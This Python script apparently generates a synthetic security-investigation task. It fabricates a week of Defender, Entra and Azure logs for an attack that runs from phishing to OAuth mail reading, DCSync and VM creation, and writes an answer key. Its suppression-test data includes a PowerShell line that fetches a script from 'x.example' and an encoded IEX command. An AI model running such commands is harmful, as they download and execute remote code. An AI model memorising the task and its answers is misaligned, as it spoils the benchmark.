"""gen.py ROOT: one week of a company with one attack that crosses five products. Prints the answers."""
import datetime as dt, hashlib, json, os, random, sys, uuid
R = random.SystemRandom(); D = sys.argv[1]; now = dt.datetime(2027, 3, 10, 12); iso = lambda d: d.strftime("%Y-%m-%dT%H:%M:%SZ"); mi = lambda n: dt.timedelta(minutes=n); back = lambda h: now - dt.timedelta(hours=h)
for x in ("tables", "xdr"): os.makedirs(f"{D}/{x}", exist_ok=True)
names = ["ada", "leo", "nina", "tom", "hugo", "vera", "omar", "sara", "ines", "paul", "eva"]; everybody = names + ["mia"]; upn = lambda p: f"{p}@lantern.example"; uid = {p: str(uuid.UUID(int=R.getrandbits(128))) for p in everybody}
T = {k: [] for k in ("AlertInfo", "AlertEvidence", "EmailEvents", "CloudAppEvents", "MicrosoftGraphActivityLogs", "IdentityLogonEvents", "IdentityDirectoryEvents", "AzureActivity")}
def alert(w, title, cat, sev, src, tech, *ev):
    i = f"al{R.getrandbits(48):012x}"; T["AlertInfo"].append({"Timestamp": iso(w), "AlertId": i, "Title": title, "Category": cat, "Severity": sev, "ServiceSource": src, "AttackTechniques": tech})
    for kind, k, v in ev: T["AlertEvidence"].append({"Timestamp": iso(w), "AlertId": i, "EntityType": kind, "AccountUpn": "", "DeviceName": "", "Application": "", "RemoteIP": "", **{k: v}})
O, E, I, C, A, P = ("Microsoft Defender for Office 365", "Microsoft Defender for Endpoint", "Microsoft Defender for Identity", "Microsoft Defender for Cloud Apps", "Microsoft Defender for Cloud", "Microsoft Entra ID Protection")
s = now - mi(R.randint(1300, 1700)); svc = R.choice(["svc-backup", "svc-print", "svc-reports", "svc-scan"]); dev = f"lt-{R.choice(names)}"; ip = f"198.51.100.{R.randint(20, 220)}"
app = R.choice(["Docs Viewer", "Budget Helper", "Smart Signature", "File Bridge"]) + " " + R.choice(["Plus", "Pro", "365"]); dom = R.choice(["sharedocs", "cloudpapers", "teamfiles", "quicksign"]) + ".example"
# Mail
box = []
def mail(w, a, to, sub): m = hashlib.sha1(f"{w}{to}{R.random()}".encode()).hexdigest()[:12]; T["EmailEvents"].append({"Timestamp": iso(w), "NetworkMessageId": m, "SenderFromAddress": a, "RecipientEmailAddress": upn(to), "Subject": sub, "DeliveryAction": "Delivered"}); box.append({"Id": m, "Received": iso(w), "From": a, "To": upn(to), "Subject": sub}); return m
for _ in range(260): p = R.choice(everybody); mail(back(R.uniform(1, 165)), *R.choice([("news@paper.example", p, "The news of today"), (f"hello@{dom}", p, "Your monthly summary"), ("shop@bulbs.example", p, "Your order"), (upn(R.choice(names)), p, R.choice(["Friday", "Meeting", "Lunch"]))]))
for p in everybody: mail(back(R.uniform(60, 90)), "vera@lantern.example", p, "Budget 2027, first version")
to = ["mia"] + R.sample(names, R.randint(5, 8)); evil = []
for k, p in enumerate(to): evil.append(mail(s + mi(k), f"{R.choice(['share', 'docs', 'noreply'])}@{dom}", p, R.choice(["Shared with you: Budget 2027", "Reminder: Budget 2027 is waiting"])))
# The app: Mia says yes, and it reads
def cloud(w, act, p, ob, addr): T["CloudAppEvents"].append({"Timestamp": iso(w), "ActionType": act, "Application": "Microsoft 365", "AccountDisplayName": p.capitalize(), "IPAddress": addr, "ObjectName": ob})
for _ in range(140): p = R.choice(everybody); cloud(back(R.uniform(.5, 165)), R.choice(["FileAccessed", "FileDownloaded", "MailItemsAccessed", "FileModified"]), p, R.choice(["orders.xlsx", "photo.png", "plan.docx"]), "10.20.1.9")
for a, p in (("Room Calendar", "tom"), ("Travel Booking", "sara")): cloud(back(R.uniform(80, 160)), "Consent to application.", p, a, "10.20.1.9")
c = s + mi(R.randint(20, 50)); cloud(c, "Consent to application.", "mia", app, "10.20.1.22"); aid = {app: str(uuid.UUID(int=R.getrandbits(128))), "Room Calendar": str(uuid.UUID(int=R.getrandbits(128))), "Outlook": str(uuid.UUID(int=R.getrandbits(128)))}
def graph(w, p, a, uri, code, addr, scopes): T["MicrosoftGraphActivityLogs"].append({"TimeGenerated": iso(w), "UserId": uid[p], "AppId": aid[a], "RequestMethod": "GET", "RequestUri": "https://graph.microsoft.com/v1.0" + uri, "ResponseStatusCode": code, "IPAddress": addr, "Scopes": scopes})
for _ in range(170): p = R.choice(everybody); a = R.choice(["Outlook", "Outlook", "Room Calendar"]); graph(back(R.uniform(.5, 165)), p, a, "/me/calendar/events" if a == "Room Calendar" else f"/me/messages/AAMk{R.getrandbits(40):010x}", 200, "10.20.1.9", "Calendars.Read" if a == "Room Calendar" else "Mail.ReadWrite")
ids = [f"AAMk{R.getrandbits(40):010x}" for _ in range(R.randint(23, 47))]
for i in ids:
    for _ in range(R.choice([1, 1, 1, 2, 3])): graph(c + mi(R.uniform(3, 60)), "mia", app, f"/me/messages/{i}", 200, ip, "Mail.Read offline_access")
for _ in range(R.randint(6, 12)): graph(c + mi(R.uniform(3, 60)), "mia", app, f"/me/messages/AAMk{R.getrandbits(40):010x}", 429, ip, "Mail.Read offline_access")
graph(c + mi(2), "mia", app, "/me/messages?$search=password", 200, ip, "Mail.Read offline_access")
# The service account, from a computer where it never works. Then it asks the domain for all the passwords
own = {"svc-backup": "srv-files", "svc-print": "srv-print", "svc-reports": "srv-pay", "svc-scan": "srv-mail"}
def logon(w, who, d, res="LogonSuccess"): T["IdentityLogonEvents"].append({"Timestamp": iso(w), "ActionType": res, "AccountUpn": upn(who), "DeviceName": d, "Protocol": "Kerberos", "DestinationDeviceName": "dc-1"})
for q, d in own.items():
    for k in range(R.randint(10, 16)): logon(back(R.uniform(1, 165)), q, d)
for p in everybody:
    for k in range(R.randint(5, 9)): logon(back(R.uniform(1, 165)), p, f"lt-{p}")
g = c + mi(R.randint(90, 160))
for k in range(3): logon(g + mi(k * 4), svc, dev)
T["IdentityDirectoryEvents"] += [{"Timestamp": iso(back(R.uniform(1, 160))), "ActionType": R.choice(["Group Membership changed", "Account Password changed"]), "AccountUpn": upn("hugo"), "DeviceName": "lt-hugo", "DestinationDeviceName": "dc-1"} for _ in range(12)] + [{"Timestamp": iso(g + mi(15)), "ActionType": "Directory Services replication", "AccountUpn": upn(svc), "DeviceName": dev, "DestinationDeviceName": "dc-1"}]
z = g + mi(60); T["AzureActivity"] += [{"TimeGenerated": iso(back(R.uniform(2, 160))), "Caller": upn("hugo"), "OperationNameValue": "MICROSOFT.STORAGE/STORAGEACCOUNTS/WRITE", "ActivityStatusValue": "Success", "CallerIpAddress": "10.20.1.12"} for _ in range(8)] + [{"TimeGenerated": iso(z + mi(k)), "Caller": upn(svc), "OperationNameValue": "MICROSOFT.COMPUTE/VIRTUALMACHINES/WRITE", "ActivityStatusValue": "Success", "CallerIpAddress": ip} for k in range(4)]
# The alerts of the attack, and the ones of every day
alert(s + mi(18), "A potentially malicious URL click was detected", "InitialAccess", "High", O, "T1566", ("User", "AccountUpn", upn("mia")), ("MailMessage", "AccountUpn", upn("mia")))
alert(c + mi(9), "Suspicious OAuth app reads mail", "Collection", "Medium", C, "T1114", ("CloudApplication", "Application", app), ("User", "AccountUpn", upn("mia")), ("Ip", "RemoteIP", ip))
alert(g + mi(16), "Suspected DCSync attack", "CredentialAccess", "High", I, "T1003.006", ("User", "AccountUpn", upn(svc)), ("Machine", "DeviceName", dev), ("Machine", "DeviceName", "dc-1"))
alert(z + mi(5), "Unusual creation of virtual machines", "Impact", "High", A, "T1496", ("User", "AccountUpn", upn(svc)), ("Ip", "RemoteIP", ip))
for _ in range(9): p = R.choice(names); alert(back(R.uniform(1, 160)), *R.choice([("Unfamiliar sign-in properties", "InitialAccess", "Low", P, "T1078"), ("Suspicious PowerShell command line", "Execution", "Medium", E, "T1059.001"), ("Email reported by user as malware or phish", "InitialAccess", "Low", O, "T1566")]), ("User", "AccountUpn", upn(p)), ("Machine", "DeviceName", f"lt-{p}"))
log = [{"CreationTime": iso(back(R.uniform(1, 4000))), "Operation": R.choice(["MailItemsAccessed", "FileAccessed", "Send", "FileDownloaded", "UserLoggedIn"]), "UserId": upn(R.choice(everybody)), "ClientIP": "10.20.1.9"} for _ in range(900)] + [{"CreationTime": iso(c + mi(R.uniform(3, 60))), "Operation": "MailItemsAccessed", "UserId": upn("mia"), "ClientIP": ip} for _ in range(12)]
json.dump(sorted(log, key=lambda r: r["CreationTime"]), open(f"{D}/xdr/audit.json", "w"))
json.dump(box, open(f"{D}/xdr/mailboxes.json", "w")); types = {"Timestamp": "datetime", "TimeGenerated": "datetime", "ResponseStatusCode": "int"}
for n, rows in T.items():
    rows.sort(key=lambda r: next(iter(r.values())))
    with open(f"{D}/tables/{n}.jsonl", "w") as f: f.writelines(json.dumps(r) + "\n" for r in rows)
json.dump({"now": iso(now), "tables": {n: {k: types.get(k, "string") for k in r[0]} for n, r in T.items()}}, open(f"{D}/tables/schema.json", "w"))
# The noise that Hugo makes each night, and what looks like it
good = "powershell.exe -File C:\\IT\\inventory.ps1"; t = "Suspicious PowerShell command line"; noise = [(t, good, "svc-inventory", f"lt-{p}", "powershell.exe") for p in R.sample(names, 9)] + [(t, "powershell.exe -WindowStyle Hidden -File C:\\Users\\omar\\Downloads\\inventory.ps1", "omar", "lt-omar", "powershell.exe"), ("A file was hidden in a stream", "cmd.exe /c more", "eva", "lt-eva", "cmd.exe")]
R.shuffle(noise); row = lambda k, n: {"Id": k, "Title": n[0], "CommandLine": n[1], "Account": n[2], "Device": n[3], "FileName": n[4]}; json.dump([row(k, n) for k, n in enumerate(noise)], open(f"{D}/xdr/noise.json", "w"))
later = [(t, good, "svc-inventory", "lt-new", "powershell.exe", 1), (t, good, "svc-inventory", "srv-files", "powershell.exe", 1), (t, good, "paul", "lt-paul", "powershell.exe", 0), (t, good + "; Invoke-WebRequest http://x.example/a.ps1", "svc-inventory", "lt-ada", "powershell.exe", 0), (t, "powershell.exe -EncodedCommand SQBFAFgA", "svc-inventory", "dc-1", "powershell.exe", 0), ("Suspected DCSync attack", good, "svc-inventory", "lt-eva", "powershell.exe", 0)]
print(f"account={svc}\napp={app}\nread={len(ids)}\ndevice={dev}"); json.dump({"evil": sorted(evil), "later": [{**row(k, n), "good": n[5]} for k, n in enumerate(later)], "app": app, "svc": svc, "device": dev}, open(f"{D}/xdr/secret.json", "w"))
